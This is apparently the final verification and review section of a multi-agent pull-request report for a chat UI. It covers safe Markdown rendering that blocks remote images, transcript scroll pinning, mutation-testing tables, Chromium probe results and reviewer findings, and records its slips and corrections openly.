- **Tests.** **47 new test runs** (M-1 to M-14 30, S-1 to S-3 3, C-1 to C-5 5, W-1 2, T-1 to T-7 7) and **1 ported case** (the `a2ui` pin that pins the exact `sendText(opt)` call), none retired. `bf664` goes 11 -> 15 (T-1 to T-4) -> 16 (T-5, revision 3) -> 18 (T-6 and T-7, revision 4). C-2 and T-4 pass on the base by design: they are guards.
- **The files equal the Architect's emitted files by sha256, where the record shows it.** After M1 the two BF-1140 test files equal the oracle; after M4 all 12 changed files equal the stage-m4 oracle; after revision 3's repair `ProfileChatTab.tsx` (`D499DA3D68C58E6E...DD91C`) and `ProfileChatTab.bf664.test.tsx` (`0260D2D8244F1B86...D901`) equal the revision 3 oracle. The revision 4 oracle (`oracle-bf1140-r4/m6`) holds `ProfileChatTab.tsx` `FDFD2BF8C144257688B4D46A10E618AF33F6C57EF7802A491C5113058F0F3755` and the test file `6C548870B302105D58B773A868631DE6DB3FA6314199E711F4CD59E7EBB5ED7A`. The repair after the first code review (4 edits in 2 files, +8 -4) came from the Architect's ruling. Builders, all `claude-sonnet-5.5`: `bf1140-m1m2` (15:16 to 15:46Z, 96 tool calls), `bf1140-repair-1` (537 s), `bf1140-m3m4` (16:34 to 16:42Z, 53 tool calls), `bf1140-m5m6`, `bf1141-repair-1` (agent `dd2449c9`, 499 s, about 15 tool calls) and `bf1141-repair-2` (agent `cd1c56df`, about 25 minutes, six of them waiting for the other lane's pytest). The Chromium probe (`bf1140-probe-author`, 2,025 lines, four repair Builders) is a lab file and not in the pull request.
- Not changed, as the contract's section 8 lists: `ChatMessageRow.tsx` and its `pre-wrap` bubble, the Captain's rows and system rows in crew rooms, card detection and what a card click sends, the stored text and request history, when and how the transcript scrolls to a new message, the plain previews, `EntryReader`, image and DOCX artifacts, the vessel's routes and headers, and the desktop app.

### Red first and the focused sets

Every Vitest run went through the guarded wrapper (one worker, a memory cap and a time limit), beside the main lane's gates once they ran. **The base** (the tree of `30ef06548`, 14:39 to 14:41Z, idle host): Run C 12 files 74 tests (31.5 s, 412 MB), D 4 files 54 (15.8 s, 467 MB), E without the two new files 7 files 140 (19.1 s, 548 MB), F 11 files 208 (37.2 s, 472 MB), all passed. Run A is the component's test file and B the surfaces' test file, both new. **`not wrapped in act` lines of the base:** that capture had no console output, so its "0" was wrong; measured later on a clean copy of the base tree (`D:\ProbOS-worktrees\speech-hxi-f149`) with the verbose reporter, counted from stderr by `stderr | <file>` header: **C 1** (`ArtifactDrawer.version-selector`), **D 236** (`BuildQueueApprove.bf937` 20, `BuildReview.bf978` 216), **E 1** (`bf664`), **F 27** (`ProfileChatTabVoice` 3, `crewScope.f264` 1, `crewSession` 23).

| Step | Result |
|---|---|
| M1 (TA-1 and TA-2 on the base's production code) | Run C on the base 74 passed (1 act line). **Run A: the file fails to load** (`Failed to resolve import "../AgentMarkdown"`). **Run B: 3 of 3 fail at the `<img>` count** (S-1, S-2, S-3 at test line 44) |
| M2 (A-1 to A-8) | A 28, B 3, C 74, D 54; act lines C 1, D 236 (the base's) |
| Repair after the first code review (M-9 +2 runs, M-10 +1 assertion) | A 30, B 3, C 74, D 54; my own check after it (16:25Z) the same, act C 1, D 236 |
| M3 (TB-1 to TB-3 on the base's production files; Run E) | **7 failed of 147**: the ported `a2ui` pin (at `a2ui.test.tsx:91`), C-1 (at `getByText('Ready.')`), C-3 (at `getByText('Before')`, after its premises passed), C-4 (at its premise: react-markdown never called, 0 against at least 3), C-5, and W-1 in both runs (at the `<br>` count); 140 passed, C-2 among them |
| M4 (B-1 to B-6) | C 74 (act 1), E 147 (act 1: `bf664`), F 208 (act 27); the new files have 0 act lines. My own check (16:42 to 16:44Z): the same |
| M5 (T-1 to T-4, +84 lines; Run E on the base's `ProfileChatTab.tsx`) | **3 failed of 151**: T-1 (the view is not moved), T-2 and T-3 (no observer watches the box); 148 passed, T-4 among them (the guard for the fallback) |
| M6 (the observer effect, +13 lines) | E 151, F 208 passed; acts E 1, F 27; my own check the same, `tsc -b` exit 0 |
| Revision 3's repair (T-5; `bf1141-repair-1`) | red on the tests alone: **152 run, exactly 1 failed, T-5** (at `bf664.test.tsx:624`, received `[]`); after the three production edits E 152 (`bf664` 16), F 208; acts E 1, F 27 |
| Revision 4's repair (T-5 rewritten, T-6 and T-7, a clamping setter; `bf1141-repair-2`) | red with only the test file changed: **`bf664` 18 run, exactly 2 failed**: T-6 at its first `toHaveLength(0)` (3 writes received) and T-7 at its last `toEqual` (`[]` received); after the production edits E 154, F 208 |

**The orchestrator's own guarded runs.** After the first candidate (15:50 to 15:52Z): A 28, B 3, C 74, D 54. After revision 3's repair (17:42 to 17:44Z, beside the main lane's gate): Run E 9 files **152 passed** (24.8 s, peak 592 MB, 1 act line in `bf664`), Run F 11 files **208 passed** (39.8 s, peak 505 MB, 27 act lines). **On the final files** (revision 4; 18:39 to 18:41Z): Run E 9 files **154 passed**, Run F 11 files **208 passed**. **`not wrapped in act`:** the existing warnings are unchanged (C 1, D 236, F 27 throughout; E 1 until revision 4). From revision 4 the file total of `bf664` reads 2, because the new T-7 adds one (the thread switch's asynchronous load): a new case with no base, as the contract expected for T-1 to T-7. The new test files read 0.

### Campaign of record

The mutation campaign has **33 rows**: 27 at the draft; row 3 corrected in revision 1 (it did not compile); rows 1, 3, 4 and 7 changed and row 28 added in revision 2 (the words of an image); rows 29 to 32 added in revision 3; and rows 24, 25 and 29 to 32 changed and row 33 added in revision 4 (the echo design). It ran in two parts in the lab tree `D:\ProbOS-worktrees\speech-hxi-lab1312s3` (not the work tree, which the reviews read; `ui/src` synced from it, 994 files identical, `ui/index.html` equal by sha256), through `tools/run_rows_bf1140.py` and the guarded wrapper beside the other lane's gate, one run at a time. **Part A** (rows 1 to 23 and 28, before the BF-1141 repairs' last form; 18:04 to 18:14Z): the baseline of the six test files passed **70 of 70**; each of the 24 rows was killed by every case its cell names; 25 runs, 0 restore failures, no run not as expected. **Part B** (rows 24 to 27 and 29 to 33, after it; 18:41 to 18:45Z): the baseline passed **72 of 72**; each of the nine rows was killed by every case its cell names (row 30 by T-6, rows 31 and 32 by T-5 and T-7, row 33 by T-5); 10 runs, 0 restore failures, no run not as expected. All 33 rows are killed.

| Run | Part | File | Named killer | Counts | Cases that failed (the named killer in bold) |
|---|---|---|---|---|---|
| BASE (rows 1 to 23 and 28) | none | none (baseline: the six test files of the campaign) | none | 70 passed (70) | none |
| 1 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-5 | 1 failed, 29 passed (30) | **M-5** |
| 2 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-1 [full, collapsed and shortcut reference] | 3 failed, 27 passed (30) | **M-1 : collapsed reference**, **M-1 : full reference**, **M-1 : shortcut reference** |
| 3 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-1 [inline, protocol-relative, on the vessel], M-2, M-4, M-5, M-9 [inside an image, inside a linked image], M-10, S-1, S-2, S-3, C-1, W-1 | 17 failed, 23 passed (40) | **C-1**, **M-1 : inline**, **M-1 : on the vessel**, **M-1 : protocol-relative**, **M-10**, **M-2**, **M-4**, **M-5**, **M-9 : inside a linked image**, **M-9 : inside an image**, **S-1**, **S-2**, **S-3**, **W-1** |
| 4 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-1, M-2, M-4, M-5, M-9 [a line feed, a carriage return and a line feed, inside bold, inside an image, inside a linked image], M-10, S-1, S-2, S-3, C-1, C-5, W-1 | 24 failed, 16 passed (40) | **C-1**, **C-5**, **M-1**, **M-10**, **M-2**, **M-4**, **M-5**, **M-9 : a carriage return and a line feed**, **M-9 : a line feed**, **M-9 : inside a linked image**, **M-9 : inside an image**, **M-9 : inside bold**, **S-1**, **S-2**, **S-3**, **W-1** |
| 5 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-4 | 1 failed, 29 passed (30) | **M-4** |
| 6 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-10, S-3 | 2 failed, 31 passed (33) | **M-10**, **S-3** |
| 7 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-9 [a line feed, a carriage return and a line feed, inside bold, inside an image, inside a linked image], M-10, S-1, S-3, C-5, W-1 | 11 failed, 29 passed (40) | **C-5**, **M-10**, **M-9 : a carriage return and a line feed**, **M-9 : a line feed**, **M-9 : inside a linked image**, **M-9 : inside an image**, **M-9 : inside bold**, **S-1**, **S-3**, **W-1** |
| 8 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-2, M-7 | 6 failed, 24 passed (30) | **M-2**, **M-7** |
| 9 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-6, S-1, S-2, S-3, C-1, W-1 | 7 failed, 33 passed (40) | **C-1**, **M-6**, **S-1**, **S-2**, **S-3**, **W-1** |
| 10 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-8, C-3 | 2 failed, 33 passed (35) | **C-3**, **M-8** |
| 11 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-11 | 1 failed, 29 passed (30) | **M-11** |
| 12 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-12 | 1 failed, 29 passed (30) | **M-12** |
| 13 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-12 | 1 failed, 29 passed (30) | **M-12** |
| 14 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-13, C-4 | 2 failed, 33 passed (35) | **C-4**, **M-13** |
| 15 | BF-1140 | `ui/index.html` | M-14 | 1 failed, 29 passed (30) | **M-14** |
| 16 | BF-1140 | `ui/src/components/IntentSurface.tsx` | S-1 | 1 failed, 2 passed (3) | **S-1** |
| 17 | BF-1140 | `ui/src/components/artifacts/ArtifactViewer.tsx` | S-3 | 1 failed, 2 passed (3) | **S-3** |
| 18 | BF-1140 | `ui/src/components/wardroom/WardRoomThreadDetail.tsx` | S-2 | 1 failed, 2 passed (3) | **S-2** |
| 19 | slice | `ui/src/components/wardroom/WardRoomPostItem.tsx` | W-1 | 2 failed, 0 passed (2) | **W-1** |
| 20 | slice | `ui/src/components/profile/ProfileChatTab.tsx` | C-3 | 1 failed, 4 passed (5) | **C-3** |
| 21 | slice | `ui/src/components/profile/ProfileChatTab.tsx` | C-1, C-3, C-4, C-5 | 4 failed, 1 passed (5) | **C-1**, **C-3**, **C-4**, **C-5** |
| 22 | slice | `ui/src/components/profile/ProfileChatTab.tsx` | C-2 (the system note) | 1 failed, 4 passed (5) | **C-2** |
| 23 | slice | `ui/src/components/profile/ProfileChatTab.tsx` | C-2 (his own text) | 1 failed, 4 passed (5) | **C-2** |
| 28 | BF-1140 | `ui/src/components/ui/AgentMarkdown.tsx` | M-9 [inside an image, inside a linked image] | 2 failed, 28 passed (30) | **M-9 : inside a linked image**, **M-9 : inside an image** |
| BASE (rows 24 to 27 and 29 to 33) | none | none (baseline: the six test files of the campaign) | none | 72 passed (72) | none |
| 24 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-2, T-6 | 2 failed, 16 passed (18) | **T-2**, **T-6** |
| 25 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-1, T-3, T-5, T-6 (its last assertion), T-7 | 5 failed, 13 passed (18) | **T-1**, **T-3**, **T-5**, **T-6**, **T-7** |
| 26 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-3 | 1 failed, 17 passed (18) | **T-3** |
| 27 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-3 | 1 failed, 17 passed (18) | **T-3** |
| 29 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-5, T-7 | 2 failed, 16 passed (18) | **T-5**, **T-7** |
| 30 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-6 (its last assertion) | 1 failed, 17 passed (18) | **T-6** |
| 31 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-5, T-7 | 2 failed, 16 passed (18) | **T-5**, **T-7** |
| 32 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-5 (its first late event), T-7 | 2 failed, 16 passed (18) | **T-5**, **T-7** |
| 33 | BF-1141 | `ui/src/components/profile/ProfileChatTab.tsx` | T-5 (its second late event) | 1 failed, 17 passed (18) | **T-5** |

### Type check, the whole UI suite and the browser

`npx tsc -b` (guarded): exit 0 four times: on the staged BF-1140 candidate in 21.8 s (peak 1,376 MB), on the slice candidate in 21.2 s (peak 1,434 MB), on the BF-1141 candidate in 20.6 s, and on revision 4's candidate in 20.7 s (peak 1,397 MB).

**The whole UI suite** (`npx vitest run --maxWorkers=1 --cache=false --shard=i/3`, one worker, through the orchestrator's runner `tools\run_suite_bf1089.ps1`, which also compares the live archive file before and after) on the revision 4 files: the work tree at 18:45Z (`HEAD:ui` `726dc0f5f994`, the tree of commit 2, plus the two BF-1141 files, which are byte-equal to commit 3's; commit 3's `ui/` tree is `ef303e0bd8ea`), after the other lane's gate had ended (18:39Z). Shard 1 of 3 (18:45:41Z to 18:53:12Z, 449.5 s, peak 1,389 MB): 199 files, **2,241 tests passed**; shard 2 of 3 (18:53:14Z to 19:00:47Z, 451.6 s, peak 1,250 MB): 199 files, **2,694 tests passed**; shard 3 of 3 (19:00:48Z to 19:07:55Z, 424.5 s, peak 1,435 MB): 198 files, **2,335 tests passed and 1 skipped**. Together **596 test files and 7,270 tests passed with 1 skipped**: the base's 592 files and 7,223 tests passed with 1 skipped (BF-1137's final files) plus the 4 new test files and the 47 new runs, as the contract predicts; the 596 files are all the test files under `ui/src` (counted on the tree), so every `IntentSurface` file ran. The live archive file was unchanged each time. The same suite on the earlier candidate (staged tree `098b71e1`, before the repairs of BF-1141's review; 17:05 to 17:28Z) passed the same 596 files with 7,267 tests passed and 1 skipped (+3 with the repairs: `bf664` went from 15 to 18 runs). CI's `ui-tests` job runs the whole suite and the build on the merge ref.

**The browser** (Chromium 148.0.7778.96, Playwright 1.60.0). The probe is a lab file and not part of the pull request: `bf1140-probe.spec.ts` with its two configs and a lab-only copy of the isolation helper, in the lab tree `D:\ProbOS-worktrees\speech-hxi-lab1312s3`, on port 5241, run through `tools/playwright_beside.ps1` after the other lane's END note; 21 runs: 11 rows at 1280 wide (d1280), 5 at 480 wide (c480) and 5 at 390 wide (m390), the last two only for the crew-room rows. The **base run** (18:52Z, 114 s; the lab synced to the clean copy of the base tree `D:\ProbOS-worktrees\speech-hxi-f149`, `HEAD:ui` `fb125c149895`): **15 failed and 6 passed**: the base fails the product rows by design and passes the controls (Q-4b and Q-6 at the three sizes). The **candidate run** (18:54Z, 84 s; the lab synced to the work tree: 994 files identical and `index.html` equal by sha256; the revision 4 files, which are byte-equal to commit 3's): **21 passed and 0 failed**, every row with every verdict. In the table, Q-1 counts the requests to the host for a remote image (3,000 ms of waiting) on the five surfaces; Q-2 and Q-3 are the formatting of a crew-room reply and of a Ward Room reply; Q-4 is the red line above the composer with the view at its end; Q-4b is the same with the view scrolled up by 300 px (a control: the reader is not moved); Q-5 is the click on the link; Q-6 is the control that the reply shows and the composer is empty and enabled. The first run of Q-5 on the candidate found a fault of the probe, repaired before these runs (see Review).

| Row | Size | Candidate | Base | Measured on the candidate | Measured on the base |
|---|---|---|---|---|---|
| Q-1a main chat | d1280 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 1 request(s) to the host in 3000 ms; 0 link |
| Q-1b Ward Room first post | d1280 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 1 request(s) to the host in 3000 ms; 0 link |
| Q-1c Ward Room reply | d1280 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 0 request(s) to the host in 3000 ms; 0 link |
| Q-1d Markdown artifact | d1280 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 1 request(s) to the host in 3000 ms; 0 link |
| Q-1e crew room | d1280 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 0 request(s) to the host in 3000 ms; 0 link |
| Q-1e crew room | c480 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 0 request(s) to the host in 3000 ms; 0 link |
| Q-1e crew room | m390 | passed (4 of 4 verdicts) | failed (2 of 5 verdicts) | 0 request(s) to the host in 3000 ms; 1 link (_blank, noopener noreferrer) | 0 request(s) to the host in 3000 ms; 0 link |
| Q-2 crew-room formatting | d1280 | passed (10 of 10 verdicts) | failed (4 of 9 verdicts) | blocks P+P+UL+PRE, gaps 8, 8, 8 px, list offset 20 px, code box scrolls (1995 > 289) and is inside the bubble: True, one-line bubble 32 px | text as typed (no blocks), one-line bubble 32 px |
| Q-2 crew-room formatting | c480 | passed (10 of 10 verdicts) | failed (4 of 9 verdicts) | blocks P+P+UL+PRE, gaps 8, 8, 8 px, list offset 20 px, code box scrolls (1995 > 294) and is inside the bubble: True, one-line bubble 32 px | text as typed (no blocks), one-line bubble 32 px |
| Q-2 crew-room formatting | m390 | passed (10 of 10 verdicts) | failed (4 of 9 verdicts) | blocks P+P+UL+PRE, gaps 8, 8, 8 px, list offset 20 px, code box scrolls (1995 > 242) and is inside the bubble: True, one-line bubble 32 px | text as typed (no blocks), one-line bubble 32 px |
| Q-3 Ward Room formatting | d1280 | passed (8 of 8 verdicts) | failed (1 of 8 verdicts) | blocks P+P+UL+PRE, gaps 8, 8, 8 px, list offset 20 px, code box scrolls (1995 > 395) and is inside the bubble: True | text as typed (no blocks) |
| Q-4 transcript at its end | d1280 | passed (1 of 1 verdicts) | failed (1 of 2 verdicts) | box lost 35 px; distance from the end 0 -> 0 px | box lost 35 px; distance from the end 0 -> 35 px |
| Q-4 transcript at its end | c480 | passed (1 of 1 verdicts) | failed (1 of 2 verdicts) | box lost 22 px; distance from the end 0 -> 0 px | box lost 22 px; distance from the end 0 -> 22 px |
| Q-4 transcript at its end | m390 | passed (1 of 1 verdicts) | failed (1 of 2 verdicts) | box lost 35 px; distance from the end 0 -> 0 px | box lost 35 px; distance from the end 0 -> 35 px |
| Q-4b transcript scrolled up | d1280 | passed (1 of 1 verdicts) | passed (1 of 1 verdicts) | scrollTop 3068 -> 3068 (scrolled up by 300 px; distance 300 -> 335) | scrollTop 3068 -> 3068 (scrolled up by 300 px; distance 300 -> 335) |
| Q-4b transcript scrolled up | c480 | passed (1 of 1 verdicts) | passed (1 of 1 verdicts) | scrollTop 2833 -> 2833 (scrolled up by 300 px; distance 300 -> 322) | scrollTop 2833 -> 2833 (scrolled up by 300 px; distance 300 -> 322) |
| Q-4b transcript scrolled up | m390 | passed (1 of 1 verdicts) | passed (1 of 1 verdicts) | scrollTop 3337 -> 3337 (scrolled up by 300 px; distance 300 -> 335) | scrollTop 3337 -> 3337 (scrolled up by 300 px; distance 300 -> 335) |
| Q-5 click on the link | d1280 | passed (10 of 10 verdicts) | failed (1 of 2 verdicts) | 1 link; 0 host requests before the click; click -> 1 new page, associated by frame, 1 host request (a navigation to the href); HXI address unchanged: True | no link |
| Q-6 control | d1280 | passed (4 of 4 verdicts) | passed (4 of 4 verdicts) | reply shown, composer empty and enabled (True) | reply shown, composer empty and enabled (True) |
| Q-6 control | c480 | passed (4 of 4 verdicts) | passed (4 of 4 verdicts) | reply shown, composer empty and enabled (True) | reply shown, composer empty and enabled (True) |
| Q-6 control | m390 | passed (4 of 4 verdicts) | passed (4 of 4 verdicts) | reply shown, composer empty and enabled (True) | reply shown, composer empty and enabled (True) |

### Review

Every review used a `Diff Reviewer` on `gpt-6.1-sol` (a different model family from the Builders), read-only. Each stage's first round used a fresh reviewer, and so did the contract's round 2; the later delta rounds of the code reviews and of the probe continued their stage's reviewer. `Size findings` were 0 in every round of the contract, of both BF-1140 code rounds, of the slice and of all three BF-1141 rounds.

**The contract.** Round 1 (1,319 s, 182 tool calls): **NOT READY**, seven findings: F1 P2 (Q-5's click failed the hygiene rule for `evil.example`), F2 P2 (C-5 mocked `stripMarkdownForSpeech` as the identity), F3 P3 (mutation row 7 did not compile under strict TypeScript), F4 P3 (C-3 accepted unresolved cards), F5 P3 ("no line is lost" was false for blank-only runs), F6 P3 (the memo and parse-cost claims were too strong), F7 P4 (an empty code block has no final newline); I verified each by reading. **Architect revision 1** (consult `a309ee4f`, 54 patches): five adopted, two adapted, and three more repaired by him (mutation row 3, section 10's first rule, a definition line of an agent's text). Round 2 (a delta, 677 s, 137 tool calls): **READY**, no finding.

**BF-1140 code review.** Round 1 (775 s): **NOT READY**, one P3 (ordinary reach, no regression): the words of an image lost a line break inside the description in a message (verified by reading `mdast-util-from-markdown/lib/index.js:804-816` and `mdast-util-to-hast/lib/handlers/text.js:19-23`). **The Architect's ruling** (consult `d087895c`): fix, 30 patches (revision 2): `rewrite` builds the link, calls `rewrite(link, keepBreaks)` and returns `linked ? link.children : [link]`; a hard break inside a description is dropped by the parser and is recorded as a Limit. Round 2 (a delta, 156 s): **READY**, no finding.

**Slice review** (agent `a46f377c`, 732 s): **READY**, no finding. It checked the role gate (roles `user`, `agent`, `system`; the three `ProfileChatTab` mounts), the cards, the content, the unchanged data, the cases and 59 test files for source pins. Not checked: the look of `whiteSpace: 'normal'` under the `pre-wrap` bubble.

**BF-1141 code review, round 1** (agent `54114083`, 905 s, 80 tool calls): **NOT READY**, one P2 (ordinary reach, not a regression): the observer reads `pinnedToBottomRef.current`, and a scroll event queued by its own previous write can arrive after a second shrink of the box and before the observer runs for it; the handler then measures the old `scrollTop` against the new, smaller box (`2000 - 333 - 1571 = 96` px, above the 80 px tolerance) and the follow is skipped. **I reproduced it in Chromium 148.0.7778.96** (shrink 600 -> 429 px, then 429 -> 333 px in a task after the first observer callback: distance 96, pinned false; the control, the second shrink in the next animation frame, ends at distance 0). My own first remedy, judging in the observer by the box's previous height, ended that scenario at distance 0, but **the Architect rejected it** (consult `architect-bf1141-fix1`, 17:23:49 to 17:28:18Z): a reader 150 px above the end in a 333 px box would be moved when the box grows to 429 px with no scroll event (54 px from the end), shrinks back, and the observer follows. **Revision 3** (his design, 29 patches): the observer follows on the flag alone and records the height it last saw (`watchedHeightRef`); the handler judges with `Math.max(box.clientHeight, watchedHeightRef.current)`.

**Round 2** (a delta, about 25 minutes): **NOT READY**, two P2, both ordinary reach, both against revision 3: (1) **a regression**: a scroll of the Captain's right after a shrink and before the observer's run is judged by the older, larger box and undone (content 2,000, recorded 429, current 333, `scrollTop` 1517: actual distance 150, supplied 54, the pin is set and the view moves to 1667), which I reproduced in Chromium with my minimal page; (2) a jump made at a size the observer never saw can still end the following (distance 171 against `max(429, 333)`), by arithmetic. **The Architect's revision 4** (consult `architect-bf1141-fix2`, session `560474ef`, 18:03 to 18:08Z; exit 4 because one `git grep` of his was denied, and the answer stands): the echo design, with two refinements (the recorded position is cleared at every scroll event; both instant moves go through `goToEnd(el)`, so that the source pin `ProfileChatTab.threadTranscript.test.tsx:578` on `el.scrollTop = el.scrollHeight` still passes); 34 patches and two PT-only edits; T-5 rewritten, T-6 and T-7 added, rows 24, 25 and 29 to 33; a Limit. **His exit rule:** if the delta review of revision 4 is not READY, or `task` or `jump` fails in Chromium (also at a device scale of 1.25), BF-1141 leaves the batch (its changes discarded, filed as its own slice with both review reports) and BF-1140 and the slice go to the gate. **The echo design in Chromium** (18:43Z, minimal page `tools/scroll_order_probe3.mjs`): it ended every scenario as his table says (`task`, `raf`, `up`, `reader`, `user`, `jump`, `return`), and at a device scale of 1.25 (heights 600.4, 429.4, 333.6) `task` and `jump` ended at distance 0, pinned, and `user` left his scroll alone. The controls reproduced the findings (revision 2's `flag` loses the pin in `task`, distance 96; revision 3's `handler` undoes his scroll in `user`; my first variant moves the reader in `reader`), except one: `jump/handler` ended at distance 0, because in that timing Chromium ran the observer's callback before the single, coalesced scroll event, so round 2's finding 2 remains an arithmetic possibility that this page did not produce.

**BF-1141 code review, round 3** (a delta of the repair, the same reviewer, agent `54114083`, 18:45Z to 19:06Z; brief `hxi/review-bf1141-r3-brief.md`, 9,863 bytes): **READY**, no finding, `Size findings: 0`. By reading and arithmetic it confirmed that both round-2 findings are resolved (a jump made at a size the observer never saw records its own position at the write, so the unchanged position still matches after a shrink; the Captain's scroll differs from the recorded position and is judged by the box as it is, and every event clears the record, so a later return to the end pins normally), that both instant write sites go through `goToEnd` (the smooth path, its fallback and `scrollIntoView` stay unrecorded, as specified), that the two source pins on `el.scrollTop = el.scrollHeight` still match, that T-6 and T-7 discriminate against revision 3, and that the named killers of rows 24, 25 and 29 to 33 are valid. Its numstat against the previous head: `ProfileChatTab.tsx` +26 -2 and `ProfileChatTab.bf664.test.tsx` +158 -0 (I checked the same numbers myself); the revision 4 files equal the oracle. It treated the extra `not wrapped in act` line of T-7 as expected (the contract asks for the new cases' lines to be reported). It did not check Chromium behaviour at fractional sizes, native anchoring, compiler execution, test or mutation execution, or the full suite. Two further limitations of position matching that it notes (they are not in the contract's Limits, and are recorded below as a follow-up): a sub-pixel mismatch between the recorded and the actual position falls back to the base's policy (safe against the old misclassification of a reader, not necessarily safe for continued following), and a first event whose position collides with the record is not distinguishable by this design. The Chromium measurement above, at a device scale of 1.25, ended `task` and `jump` at distance 0. His exit rule did not apply: BF-1141 stayed in the batch and was committed as commit 3.

**The probe's review** (the Chromium probe; three rounds, each **NOT READY**). Round 1: 12 findings (five P2, six P3 including one size finding, one P4); I verified findings 1 to 5 by reading; repair 1 reported repairs for 11 findings and left finding 10 (Vite's cache and temp file inside `node_modules` of the lab copy) untouched. Round 2 (agent `79aea9d2`, a delta, `Size findings: 0`; no snapshot of the spec existed before repair 1, so round 2 had no diff and snapshots exist from repair 1 on): findings 2, 4, 5, 7, 8, 11 and 12 resolved, 10 withdrawn; open: **P2 6** (a regression of repair 1: on the base a crew-room bubble holds one span per input line, so Q-2's new base control could not see the whole reply), **P2 1** (the hygiene snapshot preceded the last `await`), **P2 3** (the popup's first navigation was not proved) and **P3 9** (a 1/64 px slack in the containment predicate). Round 3 (a delta, about 44 minutes, `Size findings: 0`): 6, 1 and 9 resolved; remaining **P2 A** (injected-only, not a regression: a popup pending from before the click is not excluded), **P3 B** (a regression: repair 2 changed the names of Q-5's verdict keys) and **P4 C** (a comment overstated the guard). **The round-three brake** (a read-only bridge call, `architect-bf1140-probe-brake`, session `11f96cf1`, 18:36 to 18:38Z): **rescope**: A is recorded as a limit (no code), B and C are repaired with his exact text, and there is no fourth round; the orchestrator checked the delta itself (7 insertions, 4 deletions, the stale key 0 times). **The limit he recorded:** "Q-5 establishes the popup's first navigation among the navigation requests recorded after the click. A popup already pending before the click, not yet reported by the context, is not excluded by a direct check; the fixture does not create one." **The first real run** found a harness fault no review had seen: Q-5 passed every verdict (the popup's first navigation was associated by its frame) but failed on `hygiene`, two browser errors `Failed to read the 'localStorage' property from 'Window': Access is denied for this document.`, raised in the image document that the click opens by two context-level init scripts that read `localStorage` unguarded (the isolation helper's, `ui/e2e/_helpers.ts:180`, and the probe's own). A probe fault, not a product error. Repair 4 (the hygiene rule is not changed: a page error still fails the row): the probe's own script wrapped in `try`/`catch`, and a lab-only copy of the isolation helper (the repository's file is untouched; the lab's copy differs in one line: `initialStorage` is read inside a `try`/`catch`).

### Departures

None from the contract's blocks that changed what a file holds. The orchestrator records these slips and corrections:

- **The base act-line counts of the contract's revision 1 were wrong** (0, from a capture without console output); revision 2 corrected them from a run with the verbose reporter on a clean copy of the base.
- **The repair after the first code review came from the Architect's ruling** (a fix, 30 patches), not from the contract as first written.
- **The repair after the BF-1141 review came from his ruling too, and it rejected the design I had tested** (the variant that judged by the previous height would have moved a reader who had scrolled up; he caught it by arithmetic and Chromium confirmed it). Two review rounds and two rulings followed: revision 3's design had a regression of its own (found by round 2, reproduced in Chromium by my page), and revision 4 is the third design.
- **The Chromium check of his design had to wait for the other lane's gate** (no browser, dev server or `tsc` beside it); it ran at 18:43Z, after their END note at 18:42:01Z.
- **A control of my minimal page expected a loss of the pin that Chromium did not produce** in that timing (`jump/handler`, above).
- **Revision 4's `bf664` reads 2 act lines against the base's 1:** the second is T-7's, a new case with no base (see Red first).
- **The probe's last repairs were applied without a fourth review round**, by the Architect's decision at the brake. A probe's reviews by reading do not replace its first run.
- **The campaign-tools Builder died once of an infrastructure error** after writing its three files; a second Builder verified and repaired them. A brief file was written through PowerShell once instead of `create` (removed and redone). The first attempt at the whole UI suite (two shards) was refused by the runner in 2 seconds (`-WallSeconds` must be 3 to 900; it ran no test) and restarted as three shards.

### Findings recorded

**To be filed on #2034 after the merge**, numbers assigned then; the orchestrator checks #2034 for duplicates before filing. The sources are the contract's sections 2 and 9, the review reports and the orchestrator's follow-up record.

**Repaired by this batch** (to be marked repaired where the rows stand): F370 (remote images in chat and Ward Room Markdown, P2; with the desktop correction: the desktop window loads the vessel's own page, `desktop/src/main/index.ts:441`, default `http://127.0.0.1:18900`, its CSP at `desktop/src/renderer/index.html:5` is on a placeholder page, and `desktop/src` has no `onHeadersReceived`, `webRequest` or `setWindowOpenHandler`, so the desktop app is affected; corrected in #2034 comment `8083304489` and in comment `8079799229` on #2274), F3, F360 and the Ward Room reply formatting.

**New rows:**

- The desktop window sets no content policy for the vessel's page (P2, desktop).
- The HXI document has no Content-Security-Policy header (P2, the vessel; already told to the main lane on #2274).
- The desktop window has no handler for a new-tab link (P3, not measured).
